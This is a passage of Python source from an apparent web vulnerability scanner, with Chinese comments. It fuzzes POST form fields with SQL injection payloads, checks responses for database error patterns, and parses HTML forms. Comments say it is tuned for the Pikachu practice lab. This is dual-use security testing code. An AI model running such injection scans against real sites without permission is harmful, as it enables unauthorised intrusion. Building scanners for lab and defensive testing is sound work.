                            return vulnerabilities  # Found one, stop testing this input

                    await asyncio.sleep(0.1)

                except Exception as e:
                    self.logger.debug(f"Error testing command injection on form: {e}")
                    continue

        return vulnerabilities

    async def _test_sql_injection_on_forms(self, target: str) -> List[Dict[str, Any]]:
        """
        测试POST表单中的SQL注入漏洞 - 针对皮卡丘靶场优化

        Args:
            target: Target URL

        Returns:
            List of SQL injection vulnerabilities found in forms
        """
        vulnerabilities = []

        try:
            # 获取页面内容以查找表单
            response = await self._make_request(target)
            if not response or response.get('status_code') != 200:
                return vulnerabilities

            content = response.get('content', '')

            # 解析表单
            forms = self._parse_forms(content)

            for form_index, form in enumerate(forms):
                form_action = form.get('action', '')
                form_method = form.get('method', 'GET').upper()
                form_inputs = form.get('inputs', [])

                # 构建表单提交URL
                if form_action:
                    if form_action.startswith('http'):
                        form_url = form_action
                    else:
                        from urllib.parse import urljoin
                        form_url = urljoin(target, form_action)
                else:
                    form_url = target

                # 只测试POST表单
                if form_method != 'POST':
                    continue

                # 测试每个输入字段
                for input_field in form_inputs:
                    input_name = input_field.get('name', '')
                    input_type = input_field.get('type', 'text')

                    if not input_name or input_type in ['submit', 'button', 'reset']:
                        continue

                    # 测试SQL注入payload
                    for payload in self.SQL_PAYLOADS[:15]:  # 测试前15个payload
                        try:
                            # 构建POST数据
                            post_data = {}
                            for inp in form_inputs:
                                inp_name = inp.get('name', '')
                                inp_type = inp.get('type', 'text')
                                if inp_name:
                                    if inp_name == input_name:
                                        post_data[inp_name] = payload
                                    elif inp_type == 'password':
                                        post_data[inp_name] = 'test123'
                                    elif inp_type == 'email':
                                        post_data[inp_name] = 'test@test.com'
                                    else:
                                        post_data[inp_name] = 'test'

                            # 发送POST请求
                            response = await self._make_post_request(form_url, post_data)
                            if not response:
                                continue

                            content = response.get('content', '')

                            # 检查SQL注入指示器
                            for pattern in self.ERROR_PATTERNS['sql_injection']:
                                if re.search(pattern, content, re.IGNORECASE):
                                    vulnerabilities.append({
                                        'type': 'SQL Injection (Form-based)',
                                        'severity': 'High',
                                        'parameter': input_name,
                                        'payload': payload,
                                        'url': form_url,
                                        'method': 'POST',
                                        'form_index': form_index,
                                        'evidence': f"SQL error pattern found: {pattern}",
                                        'description': f'SQL injection vulnerability in form field "{input_name}"'
                                    })
                                    break  # 找到一个就够了

                            await asyncio.sleep(0.05)

                        except Exception as e:
                            self.logger.debug(f"Error testing SQL injection on form field {input_name}: {e}")
                            continue

        except Exception as e:
            self.logger.debug(f"Error testing SQL injection on forms: {e}")

        return vulnerabilities

    def _parse_forms(self, content: str) -> List[Dict[str, Any]]:
        """
        解析HTML内容中的表单

        Args:
            content: HTML content

        Returns:
            List of form dictionaries
        """
        forms = []

        try:
            import re

            # 查找所有表单
            form_pattern = r'<form[^>]*>(.*?)</form>'
            form_matches = re.findall(form_pattern, content, re.DOTALL | re.IGNORECASE)

            for form_content in form_matches:
                form_info = {
                    'action': '',
                    'method': 'GET',
                    'inputs': []
                }

                # 提取表单属性
                action_match = re.search(r'action\s*=\s*["\']([^"\']*)["\']', form_content, re.IGNORECASE)
                if action_match:
                    form_info['action'] = action_match.group(1)

                method_match = re.search(r'method\s*=\s*["\']([^"\']*)["\']', form_content, re.IGNORECASE)
                if method_match:
                    form_info['method'] = method_match.group(1)

                # 查找输入字段
                input_pattern = r'<input[^>]*>'
                input_matches = re.findall(input_pattern, form_content, re.IGNORECASE)

                for input_tag in input_matches:
                    input_info = {}

                    # 提取name属性
                    name_match = re.search(r'name\s*=\s*["\']([^"\']*)["\']', input_tag, re.IGNORECASE)
                    if name_match:
                        input_info['name'] = name_match.group(1)

                    # 提取type属性
                    type_match = re.search(r'type\s*=\s*["\']([^"\']*)["\']', input_tag, re.IGNORECASE)
                    if type_match:
                        input_info['type'] = type_match.group(1)
                    else:
                        input_info['type'] = 'text'  # 默认类型

                    if input_info.get('name'):
                        form_info['inputs'].append(input_info)

                # 查找textarea字段
                textarea_pattern = r'<textarea[^>]*name\s*=\s*["\']([^"\']*)["\'][^>]*>'
                textarea_matches = re.findall(textarea_pattern, form_content, re.IGNORECASE)

                for textarea_name in textarea_matches:
                    form_info['inputs'].append({
                        'name': textarea_name,
                        'type': 'textarea'
                    })

                # 查找select字段
                select_pattern = r'<select[^>]*name\s*=\s*["\']([^"\']*)["\'][^>]*>'
                select_matches = re.findall(select_pattern, form_content, re.IGNORECASE)

                for select_name in select_matches:
                    form_info['inputs'].append({
                        'name': select_name,
                        'type': 'select'
                    })

                if form_info['inputs']:  # 只添加有输入字段的表单
                    forms.append(form_info)

        except Exception as e:
            self.logger.debug(f"Error parsing forms: {e}")

        return forms